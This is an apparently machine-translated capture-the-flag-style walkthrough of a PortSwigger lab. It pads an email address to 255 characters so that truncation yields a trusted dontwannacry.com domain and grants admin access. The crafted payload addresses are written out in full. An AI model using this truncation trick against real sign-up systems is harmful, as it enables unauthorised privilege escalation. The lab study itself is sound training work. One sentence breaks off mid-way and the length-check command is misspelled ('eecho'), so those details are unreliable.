---
title: "Inconsistent Management of Exceptional Entries | PortSwigger"
description: >-
  Inconsistent Management of Exceptional Entries notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: lightbulb
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Inconsistent Management of Exceptional Entries

### Inconsistent Handling of Exceptional Input

{% embed URL="https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-inconsistent-handling-of-exceptional-input" %}

**Description of lab**

This lab shows poor validation of user inputs in the registration process. This logical flaw allows access to administrative features normally reserved for employees. /
Purpose: to access the administration panel and delete user **carlos**.

<figure><img src="../../.gitbook/assets/{F003D286-BE02-4F2A-A816-581F8D5EEF6F}.png" alt=""><figcaption></figcaption></figure>

**Observation initiale**

Upon registration, a validation email is sent to the address provided. /
The operating server receives ** all emails** associated with the domain and its subdomains:

```bash
@exploit-0a8c00a504628ac58246f51601c6009c.exploit-server.net
```

<figure><img src="../../.gitbook/assets/{063204D9-9DAA-44FD-87D3-B28E73186EE9}.png" alt=""><figcaption></figcaption></figure>

Thus, any address created with this domain or its subdomains is admissible.

<figure><img src="../../.gitbook/assets/{73C4204C-B05E-4969-9F0E-374462F4F4DE}.png" alt=""><figcaption></figcaption></figure>

**Identified abnormal behaviour**

By creating an email address containing a very large number of characters before the `@` symbol, we find that the field **

{% code overflow="wrap" %}
```bash
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA@exploit-0a8c00a504628ac58246f51601c6009c.exploit-server.net
```
{% endcode %}

This limit causes an inconsistency between the value actually stored and that displayed or used for security checks.

<figure><img src="../../.gitbook/assets/{DE810C79-066D-481B-A041-FDD7561AE051}.png" alt=""><figcaption></figcaption></figure>

**Operation of the fault**

The goal is to force truncation so that the registered email ends exactly with the `dontwannacry.com` confidence area.

Length verification:

{% code overflow="wrap" %}
```bash
eecho -n "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA@dontwannacry.com" | wc -c
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{74ECAC2C-F3D0-4129-A380-21927E7EFF8B}.png" alt=""><figcaption></figcaption></figure>

Once the 255 characters have been reached, the final address is constructed in this way:

{% code overflow="wrap" %}
```bash
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA@dontwannacry.com.exploit-0a8c00a504628ac58246f51601c6009c.exploit-server.net
```
{% endcode %}

The operating server receives the email well, as it accepts all subdomains.

<figure><img src="../../.gitbook/assets/{5754FFC3-BB9A-493B-93FC-4DCE114D9A0F}.png" alt=""><figcaption></figcaption></figure>

The application, after truncation, interprets the address as belonging to the `dontwannacry.com` domain.

<figure><img src="../../.gitbook/assets/{93850A5C-CF01-4546-B764-B99452FC0F3B}.png" alt=""><figcaption></figcaption></figure>

The account is considered to be internal or trustworthy. /
Once connected, access to the **Administration Board** is allowed without additional control.

<figure><img src="../../.gitbook/assets/{C6B8D516-BD7F-4F2B-9990-8657AE424C98}.png" alt=""><figcaption></figcaption></figure>
